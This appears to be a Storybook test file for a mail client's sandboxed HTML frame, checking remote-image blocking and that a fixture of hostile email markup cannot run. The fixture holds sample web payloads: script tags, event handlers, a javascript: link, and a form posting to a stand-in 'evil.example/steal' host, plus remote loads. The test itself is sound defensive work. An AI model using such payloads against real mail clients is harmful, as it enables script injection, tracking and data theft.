import "@/mail-core/src/mail-workspace.css";
import "@/mail-core/src/mail-list-panel.css";
import type { Meta, StoryObj } from "@storybook/react-vite";
import { expect, userEvent, waitFor, within } from "storybook/test";
import { MailHtmlFrame } from "@/mail-core/src/mail-html-frame";
import { L } from "./mail-story-shared";

const NEWSLETTER = `
  <h2 style="margin:0 0 8px">Field Notes weekly</h2>
  <img src="https://images.fieldnotes.example/header.jpg" width="320" height="120" alt="Header" style="background:#e8efe9">
  <p>A newsletter with one remote image. <a href="https://fieldnotes.example/issues/42">Read online</a></p>`;

/** Everything a hostile sender might try. None of it may run, load or navigate. */
const HOSTILE = `
  <p id="visible">Hello</p>
  <script>window.__mailPwned = "script"; parent.__mailPwned = "script"</script>
  <img src="x" onerror="window.__mailPwned='onerror'; parent.__mailPwned='onerror'">
  <svg onload="parent.__mailPwned='svg'"></svg>
  <a id="js-link" href="javascript:parent.__mailPwned='link'">Click me</a>
  <form id="form" action="https://evil.example/steal" method="post"><input name="q" value="x"><button id="submit">Send</button></form>
  <meta http-equiv="refresh" content="0;url=https://evil.example/">
  <iframe src="https://evil.example/"></iframe>
  <object data="https://evil.example/x.swf"></object>
  <link rel="stylesheet" href="https://evil.example/track.css">
  <p style="background:url(https://evil.example/pixel.gif)">Tracking pixel in CSS</p>`;

const meta = {
  title: "Features/Mail/Components/HTML frame",
  component: MailHtmlFrame,
  parameters: { layout: "padded" },
  args: { html: NEWSLETTER, remoteImages: "never", L },
} satisfies Meta<typeof MailHtmlFrame>;

export default meta;

type Story = StoryObj<typeof meta>;

/** Remote images off: the notice shows and nothing is fetched from the internet. */
export const RemoteImagesBlocked: Story = {
  tags: ["vitest-ci"],
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await expect(canvas.getByRole("status")).toHaveTextContent(
      "Images from the internet are not shown.",
    );
    await expect(canvas.queryByRole("button", { name: "Show images" })).not.toBeInTheDocument();
  },
};

/** "Ask": the notice offers Show images for this message only. */
export const AskBeforeLoading: Story = {
  args: { remoteImages: "ask" },
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await userEvent.click(await canvas.findByRole("button", { name: "Show images" }));
    await waitFor(() => expect(canvas.queryByRole("status")).not.toBeInTheDocument());
  },
};

/** The frame is sandboxed without scripts, and hostile markup does nothing. */
export const HostileMarkup: Story = {
  tags: ["vitest-ci"],
  args: { html: HOSTILE, remoteImages: "never" },
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    const frame = (await canvas.findByTitle("Message content")) as HTMLIFrameElement;
    const sandbox = frame.getAttribute("sandbox") ?? "";
    await expect(sandbox).not.toContain("allow-scripts");
    await expect(sandbox).not.toContain("allow-top-navigation");
    await expect(sandbox).not.toContain("allow-forms");
    await waitFor(() => expect(frame.contentDocument?.getElementById("visible")).toBeTruthy());
    const doc = frame.contentDocument as Document;
    const win = frame.contentWindow as Window & { __mailPwned?: string };
    // Click the javascript: link and the form button; give any handler time to run.
    (doc.getElementById("js-link") as HTMLElement).click();
    (doc.getElementById("submit") as HTMLElement).click();
    await new Promise((resolve) => setTimeout(resolve, 300));
    await expect(win.__mailPwned).toBeUndefined();
    await expect((window as unknown as { __mailPwned?: string }).__mailPwned).toBeUndefined();
    await expect(frame.getAttribute("referrerpolicy")).toBe("no-referrer");
    await expect(frame.getAttribute("srcdoc")).toContain("Content-Security-Policy");
  },
};
